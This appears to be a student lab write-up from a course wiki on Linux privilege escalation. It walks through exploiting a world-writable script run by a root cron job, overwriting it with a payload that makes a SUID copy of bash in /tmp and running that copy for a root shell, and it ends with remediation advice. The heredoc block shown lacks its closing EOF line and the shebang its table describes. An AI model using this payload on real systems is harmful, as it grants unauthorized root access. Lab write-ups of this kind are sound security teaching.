## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-7-%E2%80%90-Linux-Privilege-Escalation)

# Discovery
<img width="652" height="175" alt="image" src="https://github.com/user-attachments/assets/489066fa-f43a-4486-8347-bddf432ba753" />

Execute the folowing discovery commands: 

```
cat /etc/cron.d/lab-backup
ls -la /opt/lab/bin/
```
<img width="568" height="239" alt="image" src="https://github.com/user-attachments/assets/bbff412d-08ca-46f0-a59a-0a088dab02e8" />

***

| Commands | Output |
| - | - |
| cat /etc/cron.d/lab-backup | prints the job definition. The line is the seven-field cron format from the Fundamentals: every 5 minutes (*/5), as root, run /opt/lab/bin/backup.sh. |
| ls -la /opt/lab/bin/ |  lists the folder with permission details. The d at the start means directory; rwxrwxrwx = mode 0777 = anyone may write. backup.sh itself is also rwxrwxrwx, so you may rewrite its contents directly. |

# Explotation
<img width="650" height="200" alt="image" src="https://github.com/user-attachments/assets/a5c8bb4d-b290-4bc3-9da4-a608fc57047e" />

## Step 1: Replace the script contents with a single-shot payload.
* The cat > file <<'EOF' pattern is a heredoc: cat copies its input to the file (> overwrites the file completely), and <<'EOF' means "read the input from the lines I type next, until a line containing exactly EOF". The quotes around 'EOF' stop the shell from expanding $ variables inside the text. (You could instead type this file by hand with nano /opt/lab/bin/backup.sh.)

```
cat > /opt/lab/bin/backup.sh <<'EOF'
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell

```

<img width="481" height="196" alt="image" src="https://github.com/user-attachments/assets/efebba0a-348e-4cea-bd04-92085c7463ec" />

***

| Command | Output | 
| - | - | 
| #!/bin/bash | the first line of every script, telling the system which interpreter runs it. | 
| cp /bin/bash /tmp/rootshell | cp copies a file. Here it copies the system shell to /tmp/rootshell. | 
| && | "only run the next command if the previous one succeeded". | 
| chmod u+s /tmp/rootshell | chmod changes permission bits; u+s sets the SUID bit for the owner. Because this script runs as root, the copy is owned by root with SUID - a shell anyone can run with root euid. | 

## Step 2: Wait for the scheduler
* The cron line is */5 * * * *, so cron fires at the next 5-minute boundary. Wait up to 5 minutes; nothing to do meanwhile.

## Step 3 - run the root shell.
```
/tmp/rootshell -p 
whoami
id
```

<img width="657" height="154" alt="image" src="https://github.com/user-attachments/assets/aa02736d-0652-4983-85d4-fee0840badde" />

## Proof
* You succeeded when id prints uid=0(root). To leave evidence in a file instead of a shell, use the fire-and-forget payload id > /tmp/pwned_1 in place of the cp/chmod line (> writes the command's output into the file). Then verify ownership the same way you discovered the bug:

```
ss -plunt
id > /tmp/pwned_1
ls -la /tmp/pwned_1 /tmp/rootshell
```

<img width="1255" height="294" alt="image" src="https://github.com/user-attachments/assets/b7a994fb-17ad-4761-9dbc-4a3cb7ef622d" />

## Remediation
* Never make root-owned scripts writable by others: scripts should be 0755 (owner write only), and script directories must be root-only writable (0755, owned by root). World-writable directories belong nowhere near anything root executes.
